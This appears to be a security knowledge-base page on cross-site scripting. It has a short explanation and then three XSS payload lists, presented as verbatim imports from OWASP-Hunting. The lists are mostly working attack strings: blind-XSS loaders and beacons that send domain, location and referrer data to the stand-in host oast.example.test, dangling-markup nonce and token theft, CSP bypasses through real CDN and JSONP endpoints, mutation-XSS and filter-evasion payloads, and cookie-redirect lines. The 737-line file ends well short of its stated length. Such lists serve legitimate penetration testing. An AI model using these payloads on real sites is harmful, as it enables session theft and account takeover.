<!-- status: done -->
## WEB-HUNT-03 · Cross-Site Scripting (XSS) {#web-hunt-03}

> **Source — OWASP-Hunting v1.0.2** · repo category `XSS` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-CLI-01 · XSS](#web-cli-01)

### In plain English [SRB]
Your input is reflected into a page and runs as script in the victim's browser, so you can steal sessions or act as them. The context (HTML, attribute, JS, URL) decides the payload.

### Description
Cross-Site Scripting (XSS) attacks are a type of injection in which malicious scripts are injected into otherwise benign and trusted websites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end user.

### Types of XSS
- **Reflected XSS**: Script is reflected off the web server
- **Stored XSS**: Script is permanently stored on the target server
- **DOM-based XSS**: Vulnerability exists in client-side code

### Common Attack Vectors
- Input fields
- URL parameters
- HTTP headers
- File uploads
- Comment sections

### Testing Approach
Submit JavaScript code in various input points and observe if the code gets executed in the browser.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>advanced-xss-payloads.txt</code> — 224 lines [OWASP-Hunting]</summary>

~~~~text
# Advanced XSS Payloads: Blind, JSONP, Markdown, CSP Bypass, mXSS and Modern Contexts
# Verify execution in the exact browser and context. Replace oast.example.test with a host you control. Harmless markers only.

# Blind XSS (stored, rendered later in an internal or admin view): callback loader variants
"><script src=//oast.example.test/b.js></script>
"><script src=https://oast.example.test/b.js></script>
'><script src=//oast.example.test/b.js></script>
</textarea><script src=//oast.example.test/b.js></script>
</title><script src=//oast.example.test/b.js></script>
</style><script src=//oast.example.test/b.js></script>
"><img src=x onerror="var s=document.createElement('script');s.src='//oast.example.test/b.js';document.body.appendChild(s)">
"><img src=x onerror=import('//oast.example.test/b.js')>
"><svg onload=import('//oast.example.test/b.js')>
"><input autofocus onfocus="import('//oast.example.test/b.js')">
"><details open ontoggle="import('//oast.example.test/b.js')">
javascript:import('//oast.example.test/b.js')
"><script>fetch('//oast.example.test/blind?d='+encodeURIComponent(document.domain+'|'+location.href))</script>
"><img src=x onerror="new Image().src='//oast.example.test/blind?d='+encodeURIComponent(document.domain+'|'+location.href)">
"><script>navigator.sendBeacon('//oast.example.test/blind',document.domain+'|'+location.href)</script>
"><script>new Image().src='//oast.example.test/blind?r='+encodeURIComponent(document.referrer)</script>
"><link rel=stylesheet href=//oast.example.test/blind.css>
"><iframe src=//oast.example.test/blind.html>
"><object data=//oast.example.test/blind.html>
"><meta http-equiv=refresh content="0;url=//oast.example.test/blind">

# Blind XSS in headers and out-of-band fields that internal tools may render
User-Agent: "><script src=//oast.example.test/b.js></script>
Referer: https://app.example.test/"><script src=//oast.example.test/b.js></script>
X-Forwarded-For: "><script src=//oast.example.test/b.js></script>
Cookie: x="><script src=//oast.example.test/b.js></script>
Accept-Language: "><script src=//oast.example.test/b.js></script>
filename="><script src=//oast.example.test/b.js></script>.jpg

# JSONP callback abuse (the callback name is reflected unescaped as JavaScript)
?callback=document.title='jsonp-marker';//
?callback=alert
?callback=alert(1)//
?callback=top.alert
?callback=(function(){document.title='jsonp-marker'})
?callback=jsonp_marker
?callback=a.b.c
?callback=a[0]
?callback=</script><script>document.title='jsonp-marker'</script>
?callback=/**/document.title='jsonp-marker'//
?cb=document.title='jsonp-marker';//
?jsonp=document.title='jsonp-marker';//
?jsonpcallback=document.title='jsonp-marker';//
?_callback=document.title='jsonp-marker';//
?callback=%0d%0a%0d%0adocument.title='jsonp-marker'

# JSONP used to satisfy a CSP script-src allowing a host (load as script from an allowed domain)
<script src="https://allowed.example.test/jsonp?callback=document.title='csp-jsonp-marker';//"></script>
<script src="https://allowed.example.test/api?callback=alert"></script>
<script src="https://www.google.com/complete/search?client=chrome&q=x&jsonp=alert(1)//"></script>

# Markdown renderer XSS (link, image, autolink, raw HTML passthrough)
[xss](javascript:document.title='md-marker')
[xss](JaVaScRiPt:document.title='md-marker')
[xss](java%0ascript:document.title='md-marker')
[xss](&#106;avascript:document.title='md-marker')
[xss](javascript&colon;document.title='md-marker')
[xss](data:text/html;base64,PHNjcmlwdD5kb2N1bWVudC50aXRsZT0nbWQtbWFya2VyJzwvc2NyaXB0Pg==)
[xss](  javascript:document.title='md-marker')
[xss](%20javascript:document.title='md-marker')
![x](x"onerror="document.title='md-marker')
![x](x" onerror="document.title='md-marker')
![x](javascript:document.title='md-marker')
![x](https://oast.example.test/x.png "onerror=document.title='md-marker'")
<javascript:document.title='md-marker'>
<https://app.example.test"onmouseover="document.title='md-marker'>
[a]: javascript:document.title='md-marker'
[click][a]
<details open ontoggle=document.title='md-marker'>
<img src=x onerror=document.title='md-marker'>
<svg><a xlink:href="javascript:document.title='md-marker'"><text x=20 y=20>click</text></a></svg>
[xss](https://app.example.test/ "title"onmouseover="document.title='md-marker')
`<img src=x onerror=document.title='md-marker'>`
<!--<img src="--><img src=x onerror=document.title='md-marker'//">
*<img src=x onerror=document.title='md-marker'>*
**<script>document.title='md-marker'</script>**
> <img src=x onerror=document.title='md-marker'>
* [x](javascript:document.title='md-marker')
$$<img src=x onerror=document.title='md-marker'>$$
:smile:<img src=x onerror=document.title='md-marker'>
[[javascript:document.title='md-marker']]
[x](#" onclick="document.title='md-marker')

# CSP bypass: unsafe-inline missing; script gadgets in allow-listed libraries (CSP script-src 'self' or CDN host)
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"></script><div ng-app ng-csp ng-click=$event.view.document.title='csp-ng-marker'>click</div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/prototype/1.7.2/prototype.js"></script><script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.js"></script><div ng-app ng-csp id=p ng-click=$event.view.document.title='csp-ng-marker'>click</div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/vue/2.6.14/vue.min.js"></script><div id=app>{{constructor.constructor('document.title="csp-vue-marker"')()}}</div>
<div data-bind="html:document.title='csp-ko-marker'">
<script data-main="data:,document.title='csp-require-marker'" src="https://cdnjs.cloudflare.com/ajax/libs/require.js/2.3.6/require.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.6.0/jquery.min.js"></script><div data-ga-event="x"></div>

# CSP bypass: strict-dynamic and nonce reuse / injection
<script nonce=NONCE_VALUE>document.title='csp-nonce-marker'</script>
<script src=//oast.example.test/b.js nonce=NONCE_VALUE></script>
<link rel=prefetch href=//oast.example.test/csp-prefetch>
<base href=//oast.example.test/>
<script src=/relative-script.js></script>
<meta http-equiv="Content-Security-Policy" content="script-src 'none'">

# CSP bypass: dangling markup to steal the nonce or token (no script execution needed)
<img src='//oast.example.test/steal?
<img src="//oast.example.test/steal?
<a href='//oast.example.test/steal?
<form action='//oast.example.test/steal'><input type=submit value=click><textarea name=x>
<link rel=stylesheet href='//oast.example.test/steal?
<base target='

# CSP bypass: missing directives (form-action, base-uri, object-src, frame-ancestors, default-src fallback)
<form action=//oast.example.test/csp-form method=post><input name=u value=csp-marker><button>send</button></form>
<object data="data:text/html,<script>document.title='csp-object-marker'</script>"></object>
<embed src="data:text/html,<script>document.title='csp-embed-marker'</script>">
<iframe srcdoc="<script>parent.document.title='csp-srcdoc-marker'</script>"></iframe>
<iframe src="javascript:parent.document.title='csp-iframe-marker'"></iframe>

# CSP bypass: allowed-host user content (script-src allows a host that serves user uploads)
<script src="https://uploads.allowed.example.test/user-file.js"></script>
<script src="https://storage.googleapis.com/allowed-bucket/user-file.js"></script>
<script src="https://allowed.example.test/redirect?to=//oast.example.test/b.js"></script>
<script src="https://allowed.example.test/%2e%2e%2f/user/upload.js"></script>
<script src="https://allowed.example.test/path/..%2fother/user.js"></script>

# CSP bypass: Service Worker and script-src 'self' with an upload that serves JavaScript
navigator.serviceWorker.register('/uploads/sw.js')
<script src="/uploads/user-file.js"></script>
<script src="/api/export?format=js&data=document.title%3D%27csp-self-marker%27"></script>
<script src="/jsonp?callback=document.title='csp-self-marker';//"></script>

# CSP bypass: unsafe-eval (when allowed)
<script>setTimeout("document.title='csp-eval-marker'")</script>
<script>new Function("document.title='csp-eval-marker'")()</script>
<script>eval("document.title='csp-eval-marker'")</script>

# Mutation XSS (mXSS): input that is safe when sanitised but mutates when reparsed through innerHTML
<noscript><p title="</noscript><img src=x onerror=document.title='mxss-marker'>">
<svg></p><style><a id="</style><img src=1 onerror=document.title='mxss-marker'>">
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=document.title='mxss-marker'&gt;">
<form><math><mtext></form><form><mglyph><style></math><img src onerror=document.title='mxss-marker'>
<math><mi xlink:href="data:x,<script>document.title='mxss-marker'</script>">
<svg><desc><![CDATA[</desc><script>document.title='mxss-marker'</script>]]></svg>
<svg><style><img src=x onerror=document.title='mxss-marker'></style></svg>
<table><colgroup><style><img src=x onerror=document.title='mxss-marker'></style></colgroup></table>
<svg><foreignObject><p><style></p><img src=x onerror=document.title='mxss-marker'></style></foreignObject></svg>
<listing>&lt;img src=x onerror=document.title='mxss-marker'&gt;</listing>
<xmp><p title="</xmp><img src=x onerror=document.title='mxss-marker'>">
<a href="&#x6a;avascript:document.title='mxss-marker'">x</a>
<p id="</p><img src=x onerror=document.title='mxss-marker'>">
<style><style/><img src=x onerror=document.title='mxss-marker'>
<div><style><div></style><img src=x onerror=document.title='mxss-marker'>
<select><template><style><!--</style></template><img src=x onerror=document.title='mxss-marker'>-->

# Sanitiser configuration probes (what the allow-list permits)
<a href=# onclick=document.title='san-marker'>x</a>
<a href="javascript:document.title='san-marker'">x</a>
<img src=x onerror=document.title='san-marker'>
<svg onload=document.title='san-marker'>
<math href="javascript:document.title='san-marker'">x</math>
<iframe srcdoc="<script>parent.document.title='san-marker'</script>"></iframe>
<form action="javascript:document.title='san-marker'"><button>x</button></form>
<button formaction="javascript:document.title='san-marker'" form=f>x</button>
<input type=image src=x onerror=document.title='san-marker'>
<video><source onerror=document.title='san-marker'>
<audio src onerror=document.title='san-marker'>
<body onpageshow=document.title='san-marker'>
<style>@import 'data:,*%7bx:expression(document.title=%27san-marker%27)%7d';</style>
<template><script>document.title='san-marker'</script></template>

# DOM clobbering against sanitisers (see also DOM-Based-Attacks)
<form id=x><input id=attributes>
<img name=attributes>
<form><input name=nodeName>
<form><input name=firstChild>
<img name=children>

# Dynamic import and modern JavaScript execution contexts
import('data:text/javascript,document.title="import-marker"')
import('//oast.example.test/b.js')
<script type=module>import('//oast.example.test/b.js')</script>
<script type=module>document.title='module-marker'</script>
<script type=importmap>{"imports":{"x":"data:text/javascript,document.title='importmap-marker'"}}</script><script type=module>import 'x'</script>
<script type=speculationrules>{"prefetch":[{"source":"list","urls":["//oast.example.test/speculation"]}]}</script>
<script>Function`document.title='tagged-marker'```</script>
<script>[].constructor.constructor`document.title='tagged-marker'```</script>
<script>setTimeout`document.title='tagged-marker'`</script>
<script>window['al'+'ert']`xss`</script>
<script>self['ale'+'rt'](1)</script>
<script>(()=>document.title='arrow-marker')()</script>
<script>location='javascript:document.title=%27loc-marker%27'</script>
<script>constructor.constructor('document.title="ctor-marker"')()</script>
<script>[]['filter']['constructor']('document.title="jsfuck-marker"')()</script>
<script>$=1;`${document.title='tpl-marker'}`</script>
<script>with(document)title='with-marker'</script>
<script>onerror=alert;throw 1</script>
<script>{onerror=alert}throw 1</script>
<script>throw onerror=alert,1</script>
<script>Reflect.apply(alert,window,[1])</script>

# Event handlers that fire without user interaction (HTML contexts that strip common handlers)
<body onload=document.title='ev-marker'>
<svg onload=document.title='ev-marker'>
<img src=x onerror=document.title='ev-marker'>
<input autofocus onfocus=document.title='ev-marker'>
<select autofocus onfocus=document.title='ev-marker'>
<textarea autofocus onfocus=document.title='ev-marker'>
<keygen autofocus onfocus=document.title='ev-marker'>
<details open ontoggle=document.title='ev-marker'>
<video src=x onloadstart=document.title='ev-marker'>
<audio controls ondurationchange=document.title='ev-marker'><source src=1.mp3></audio>
<marquee onstart=document.title='ev-marker'>
<div style="animation-name:x" onanimationstart=document.title='ev-marker'><style>@keyframes x{}</style></div>
<div style="transition:1s" ontransitionend=document.title='ev-marker'><style>div{width:1px}div:hover{width:2px}</style></div>
<a id=x tabindex=1 onfocusin=document.title='ev-marker'></a>
<iframe onload=document.title='ev-marker'>
<object onerror=document.title='ev-marker'>
<form onformdata=document.title='ev-marker'><button>x</button></form>
<div contenteditable onbeforeinput=document.title='ev-marker'>x</div>
<div popover id=p onbeforetoggle=document.title='ev-marker'></div><button popovertarget=p>x</button>
<img src=x onerror=document.title='ev-marker' loading=lazy>
<body onpointerrawupdate=document.title='ev-marker'>
<xss onbeforescriptexecute=document.title='ev-marker'><script>1</script></xss>
<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend=document.title='ev-marker'></xss>
~~~~

</details>

<details class="payloads"><summary><code>context-sanitizer-payloads.txt</code> — 44 lines [OWASP-Hunting]</summary>

~~~~text
# Context-Specific XSS and Sanitizer Regression Fixtures
# Harmless console/data-attribute markers only. Use an isolated browser and a lab sink.

# HTML fragment context: execution markers, no credential access or external callbacks
<img src="xss-lab-missing-image" onerror="console.log('XSS_HTML_CONTEXT_MARKER')">
<svg onload="document.documentElement.dataset.xssLab='svg-context'"></svg>

" onpointerenter="console.log('XSS_DOUBLE_QUOTE_MARKER')" data-xss-lab="

# Single-quoted attribute context: manual focus/pointer interaction may be required
' onfocus='console.log("XSS_SINGLE_QUOTE_MARKER")' data-xss-lab='

# Unquoted attribute context: whitespace can introduce another attribute only if the sink is truly unquoted
x onpointerenter=console.log('XSS_UNQUOTED_MARKER') data-xss-lab=attribute

';console.log("XSS_JS_SINGLE_MARKER");//
";console.log('XSS_JS_DOUBLE_MARKER');//
${console.log('XSS_TEMPLATE_INTERPOLATION_MARKER')}

# Script-element boundary: HTML parsing can terminate a script regardless of the surrounding JS string
</script><img src="xss-lab-script-boundary" onerror="console.log('XSS_SCRIPT_BOUNDARY_MARKER')">

</textarea><svg onload="console.log('XSS_TEXTAREA_BOUNDARY_MARKER')"></svg>
</title><img src="xss-lab-title-boundary" onerror="console.log('XSS_TITLE_BOUNDARY_MARKER')">

javascript:console.log('XSS_URL_SCHEME_MARKER')
java&#x73;cript:console.log('XSS_HTML_ENTITY_URL_MARKER')

<span data-xss-dom="XSS_DOM_CONTROL"><img src="xss-lab-dom-image" onerror="console.log('XSS_DOM_PARSE_MARKER')"></span>

<math><mtext><table><mglyph><style><!--</style><img title="--><img src=xss-lab-math onerror=console.log('XSS_MATH_ROUNDTRIP_MARKER')>"></table></mtext></math>
<svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml"><img src="xss-lab-foreign" onerror="console.log('XSS_FOREIGN_NAMESPACE_MARKER')"></div></foreignObject></svg>
<template><img src="xss-lab-template" onerror="console.log('XSS_TEMPLATE_CLONE_MARKER')"></template>

# DOM clobbering fixtures: only matter when application code reads named DOM properties as configuration
<form id="xssLabConfig"><input name="callback" value="XSS_CLOBBER_CONFIGURATION_MARKER"></form>
<a id="xssLabDestination" href="https://collector.example.test/xss/clobber-control"></a>

# Trusted Types fixture: run in an isolated page with require-trusted-types-for 'script'
<img src="xss-lab-trusted-types" onerror="console.log('XSS_TRUSTED_TYPES_MARKER')">

# CSP fixtures: nonce handling is a server policy test; never insert a real production nonce into this file
<script nonce="XSS_LAB_WRONG_NONCE">console.log('XSS_CSP_NONCE_MARKER')</script>
<img src="xss-lab-csp-handler" onerror="console.log('XSS_CSP_HANDLER_MARKER')">
~~~~

</details>

<details class="payloads"><summary><code>xss-payloads.txt</code> — 737 lines [OWASP-Hunting]</summary>

~~~~text
# XSS (Cross-Site Scripting) Payloads

# Basic XSS
<script>alert('XSS')</script>
<script>alert(1)</script>
<script>alert(123)</script>
<script>alert("XSS")</script>
<script>alert("XSS");</script>
<script>alert("hellox worldss");</script>
<script>alert("hellox worldss")</script>
<script>alert(/XSS")</script>
<script>alert(/XSS/)</script>
<script>alert(document.cookie)</script>
<script>alert(document.domain)</script>
<script>alert(window.origin)</script>
<script>alert(0%0)</script>
<script>alert(document.location)</script>
<SCRIPT>alert('XSS');</SCRIPT>
<SCRIPT>String.fromCharCode(97, 108, 101, 114, 116, 40, 49, 41)</SCRIPT>
</script><script>alert(1)</script>

# Case variation bypass
<ScRipT>alert("XSS");</ScRipT>
<ScRiPt>alert(1)</sCriPt>
foo<script>alert(1)</script>
foo<script>alert(document.cookie)</script>

# Inline JavaScript XSS
'; alert(1);
')alert(1);//
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
'; alert(document.cookie); var foo='
foo\'; alert(document.cookie);//';
\";alert('XSS');//
\\";alert('XSS');//

# IMG tag XSS
<img src=x onerror=alert('XSS')>
<img src=x onerror=alert(1)>
<img src=xss onerror=alert(1)>
<img src=javascript:alert('XSS')>
<img src="javascript:alert('XSS')">
<img src=""javascript:alert('XSS');"">
<img src="javascript:alert(&quot;XSS&quot;)">
<img src=javascript:alert(&quot;XSS&quot;)>
<img src="jAVasCrIPt:alert('XSS')">
<IMG SRC=jAVasCrIPt:alert('XSS')>
<IMG SRC="javascript:alert('XSS');">
<IMG SRC=javascript:alert('XSS')>
<img src="xss" onerror="alert(1)">
<img src="x" onerror="alert(String.fromCharCode(88,83,83))">
<img/src="x"/onerror=alert(1)>
<img src=`%00` onerror=this.onerror=confirm(1)
<img src=`%00`&NewLine; onerror=alert(1)&NewLine;
<img/&#09;&#10;&#11; src=`~` onerror=prompt(1)>
<img/src=@&#32;&#13; onerror = prompt('&#49;')
<img src=`xx:xx`onerror=alert(1)>
<img src="/" =_=" title="onerror='prompt(1)'">
<IMG """><SCRIPT>alert("XSS")</SCRIPT>">
<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>
<IMG SRC="jav ascript:alert('XSS');">
<IMG SRC="jav&#x09;ascript:alert('XSS');">
<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>
<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041>
<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>
<IMG SRC="javascript:alert('XSS')"
<IMG SRC=`javascript:alert("RSnake says, 'XSS'")`>
<IMG SRC=JaVaScRiPt:alert('XSS')>
<IMG SRC=javascrscriptipt:alert('XSS')>
<IMG SRC=" &#14;  javascript:alert('XSS');">
<img src ?itworksonchrome?\/onerror = alert(1)
<img src=asdf onerror=alert(document.cookie)>
"><img src=x onerror=window.open('https://www.google.com/');>
<IMG SRC="jav&#x0D;ascript:alert('XSS');">
<IMG SRC="jav&#x0A;ascript:alert('XSS');">

# SVG XSS
<svg/onload=alert('XSS')>
<svg onload=alert(1)>
<svg><script>alert('XSS')</script></svg>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><style>{font-family:'<iframe/onload=confirm(1)>'}
<svg><script xlink:href=data:,window.open('https://www.google.com/')></script
<svg><script x:href='https://dl.dropbox.com/u/13018058/js.js' {Opera}
<svg><script ?>alert(1)
<svg><script>//&NewLine;confirm(1);</script </svg>
<svg><script onlypossibleinopera:-)> alert(1)
<svg xmlns="http://www.w3.org/2000/svg">LOL<script>alert(123)</script></svg>
<svg xmlns="#"><script>alert(1)</script></svg>
<svg onload="javascript:alert(123)" xmlns="#"></svg>
<sVg><scRipt %00>alert&lpar;1&rpar; {Opera}
<svg contentScriptType=text/vbs><script>MsgBox+1
</svg>''<svg><script 'AQuickBrownFoxJumpsOverTheLazyDog'>alert&#x28;1&#x29; {Opera}
&#34;&#62;<svg><style>{-o-link-source:'<body/onload=confirm(1)>'}

# Body tag XSS
<body onload=alert('XSS')>
<body onpageshow=alert(1)>
<body onfocus=alert(1)>
<BODY BACKGROUND="javascript:alert('XSS')">
<BODY ONLOAD=alert('XSS')>
<BODY ONLOAD=alert('hellox worldss')>
<body onscroll=alert(XSS)><br><br><br><br><br><br>...<br><br><br><br><input autofocus>
<body/onload=&lt;!--&gt;&#10alert(1)>
<h1><font color=blue>hellox worldss</h1>

# Input tag XSS
<input onfocus=alert(1) autofocus>
<input onblur=alert(1) autofocus><input autofocus>
<input/onfocus=alert(1)/autofocus>
<input onfocus=write(XSS) autofocus>
<input onblur=write(XSS) autofocus><input autofocus>
<input/onmouseover="javaSCRIPT&colon;confirm&lpar;1&rpar;"
<INPUT TYPE="IMAGE" SRC="javascript:alert('XSS');">
<input type="text" value=`` <div/onmouseover='alert(1)'>X</div>
<input value=<><iframe/src=javascript:confirm(1)
&#00;</form><input type="date" onfocus="alert(1)">

# Event handler XSS
<div onmouseover=alert(1)>test</div>
<div onmouseover='alert&lpar;1&rpar;'>DIV</div>
<div/onmouseover='alert(1)'> style="x:">
<button onclick=alert(1)>click</button>
<a href="#" onmouseover=alert(1)>link</a>
<var onmouseover="prompt(1)">On Mouse Over</var>
<marquee onstart='javascript:alert&#x28;1&#x29;'>^__^
&#13;<blink/&#13; onmouseover=pr&#x6F;mp&#116;(1)>OnMouseOver {Firefox & Opera}

# Encoded XSS
&#60;script&#62;alert('XSS')&#60;/script&#62;
\x3cscript\x3ealert('XSS')\x3c/script\x3e
<script>alert(String.fromCharCode(88,83,83))</script>
\u003cscript\u003ealert('XSS')\u003c/script\u003e
&#34;&#62;<h1/onmouseover='\u0061lert(1)'>%00
&lt;SCRIPT&gt;alert(/XSS/.source)&lt;/SCRIPT&gt;
&lt;/TITLE&gt;&lt;SCRIPT&gt;alert(\"XSS\");&lt;/SCRIPT&gt;
&lt;INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\"&gt;
&lt;BODY BACKGROUND=\"javascript:alert('XSS')\"&gt;
&lt;BODY ONLOAD=alert('XSS')&gt;
&lt;IMG DYNSRC=\"javascript:alert('XSS')\"&gt;
&lt;IMG LOWSRC=\"javascript:alert('XSS')\"&gt;
&lt;BGSOUND SRC=\"javascript:alert('XSS');\"&gt;
&lt;BR SIZE=\"&{alert('XSS')}\"&gt;
žscriptualert(EXSSE)ž/scriptu
%253cscript%253ealert(1)%253c/script%253e
"><s"%2b"cript>alert(document.cookie)</script>
"><ScRiPt>alert(document.cookie)</script>
"><<script>alert(document.cookie);//<</script>
%22/%3E%3CBODY%20onload='document.write(%22%3Cs%22%2b%22cript%20src=http://my.box.com/xss.js%3E%3C/script%3E%22)'%3E
+ADw-script+AD4-alert(document.location)+ADw-/script+AD4-
%2BADw-script+AD4-alert(document.location)%2BADw-/script%2BAD4-
+ACIAPgA8-script+AD4-alert(document.location)+ADw-/script+AD4APAAi-
%2BACIAPgA8-script%2BAD4-alert%28document.location%29%2BADw-%2Fscript%2BAD4APAAi-

# JavaScript protocol
<a href="javascript:alert('XSS')">click</a>
<a href="javascript:void(0)" onmouseover=&NewLine;javascript:alert(1)&NewLine;>X</a>
<a href="javascript:alert(1)">
<a href=javascript:alert&lpar;document&period;cookie&rpar;>Click Here</a>
<a href="jAvAsCrIpT&colon;alert&lpar;1&rpar;">X</a>
<a href="javascript&colon;\u0061&#x6C;&#101%72t&lpar;1&rpar;"><button>
<a href="javascript:&#13; javascript:prompt(1)"><input type="X">
<a href=javascript&colon;alert&lpar;document&period;cookie&rpar;>Click Here</a>
<a aa aaa aaaa aaaaa aaaaaa aaaaaaa aaaaaaaa aaaaaaaaa aaaaaaaaaa href=j&#97v&#97script&#x3A;&#97lert(1)>ClickMe
<a href="data:text/html;base64_,<svg/onload=\u0061&#x6C;&#101%72t(1)>">X</a
<a href="data:application/x-x509-user-cert;&NewLine;base64&NewLine;,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="&#09;&#10;&#11;>X</a
<a href="data:text/html;blabla,&#60&#115&#99&#114&#105&#112&#116&#32&#115&#114&#99&#61&#34&#104&#116&#116&#112&#58&#47&#47&#115&#116&#101&#114&#110&#101&#102&#97&#109&#105&#108&#121&#46&#110&#101&#116&#47&#102&#111&#111&#46&#106&#115&#34&#62&#60&#47&#115&#99&#114&#105&#112&#116&#62&#8203">Click Me</a>
<a&#32;href&#61;&#91;&#00;&#93;"&#00; onmouseover=prompt&#40;1&#41;&#47;&#47;">XYZ</a>
<form><a href="javascript:\u0061lert&#x28;1&#x29;">X
<iframe src="javascript:alert('XSS')">
<iframe %00 src="&Tab;javascript:prompt(1)&Tab;"%00>
<iframe 00="" src="&Tab;javascript:prompt(1)&Tab;">
<object data="javascript:alert('XSS')">
<object data="javascript&colon;\u0061&#x6C;&#101%72t(1)">
<iframe/src \/\/onload = prompt(1)
<iframe/onreadystatechange=alert(1)
<iframe/onreadystatechange=\u0061\u006C\u0065\u0072\u0074('\u0061') worksinIE>
<iframe src=j&NewLine;&Tab;a&NewLine;&Tab;&Tab;v&NewLine;&Tab;&Tab;&Tab;a&NewLine;&Tab;&Tab;&Tab;&Tab;s&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;c&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;r&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;i&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;p&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;t&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&colon;a&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;l&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;e&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;r&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;t&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;28&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;1&NewLine;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;&Tab;%29></iframe>
<iframe src=j&Tab;a&Tab;v&Tab;a&Tab;s&Tab;c&Tab;r&Tab;i&Tab;p&Tab;t&Tab;:a&Tab;l&Tab;e&Tab;r&Tab;t&Tab;%28&Tab;1&Tab;%29></iframe>
<iframe src=javascript&colon;alert&lpar;document&period;location&rpar;>
<iframe/%00/ src=javaSCRIPT&colon;alert(1)
<iframe src=http://ha.ckers.org/scriptlet.html <
<iframe style="xg-p:absolute;top:0;left:0;width:100%;height:100%" onmouseover="prompt(1)">
<iframe xmlns="#" src="javascript:alert(1)"></iframe>
<form><iframe &#09;&#10;&#11; src="javascript&#58;alert(1)"&#11;&#10;&#09;;>
<iframe srcdoc='&lt;body onload=prompt&lpar;1&rpar;&gt;'>
<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%31%29%3C%2F%73%63%72%69%70%74%3E"></iframe>
<iframe/src="data:text/html;&Tab;base64&Tab;,PGJvZHkgb25sb2FkPWFsZXJ0KDEpPg==">
<iframe/src="data:text/html,<svg &#111;&#110;load=alert(1)>">
&lt;iframe src=http://ha.ckers.org/scriptlet.html&gt;
&lt;IFRAME SRC="javascript:alert('XSS');"&gt;&lt;/IFRAME&gt;
<IFRAME SRC="javascript:alert('XSS');"></IFRAME>

# DOM-based XSS
<script>document.write('<img src=x onerror=alert(1)>')</script>
<script>eval(location.hash.substr(1))</script>
<script>document.location=document.cookie</script>
javascript:alert("hellox worldss")

# Filter bypass
<scr<script>ipt>alert(1)</scr</script>ipt>
<ScRiPt>alert(1)</sCrIpT>
<script>alert(1)<!--
<script>alert(1)//
<script>/**/alert(1)</script>
<script>al\u0065rt(1)</script>
<svg><script>alert&#40;1&#41;</script>
<script ^__^>alert(String.fromCharCode(49))</script ^__^>
<script ~~~>alert(0%0)</script ~~~>
<script x> alert(1) </script 1=2>
<script itworksinallbrowsers>/*<script* */alert(1)</script
<ScRiPt 5-0*3+9/3=>prompt(1)</ScRipT giveanswerhere=?
<script /*%00*/>/*%00*/alert(1)/*%00*/</script /*%00*/
<script>+-+-1-+-+alert(1)</script>
<script>~'\u0061' ; \u0074\u0068\u0072\u006F\u0077 ~ \u0074\u0068\u0069\u0073. \u0061\u006C\u0065\u0072\u0074(~'\u0061')</script U+
<script>({0:#0=alert/#0#/#0#(0)})</script>
<script>({0:#0=alert/#0#/#0#(123)})</script>
<SCRIPT>a=/XSS/alert(a.source)</SCRIPT>
<script>ReferenceError.prototype.__defineGetter__('name', function(){alert(123)}),x</script>
<script>Object.__noSuchMethod__ = Function,[{}][0].constructor._('alert(1)')()</script>
<script>crypto.generateCRMFRequest('CN=0',0,0,null,'alert(1)',384,null,'rsa-dual-use')</script>
<<SCRIPT>alert("XSS");//<</SCRIPT>
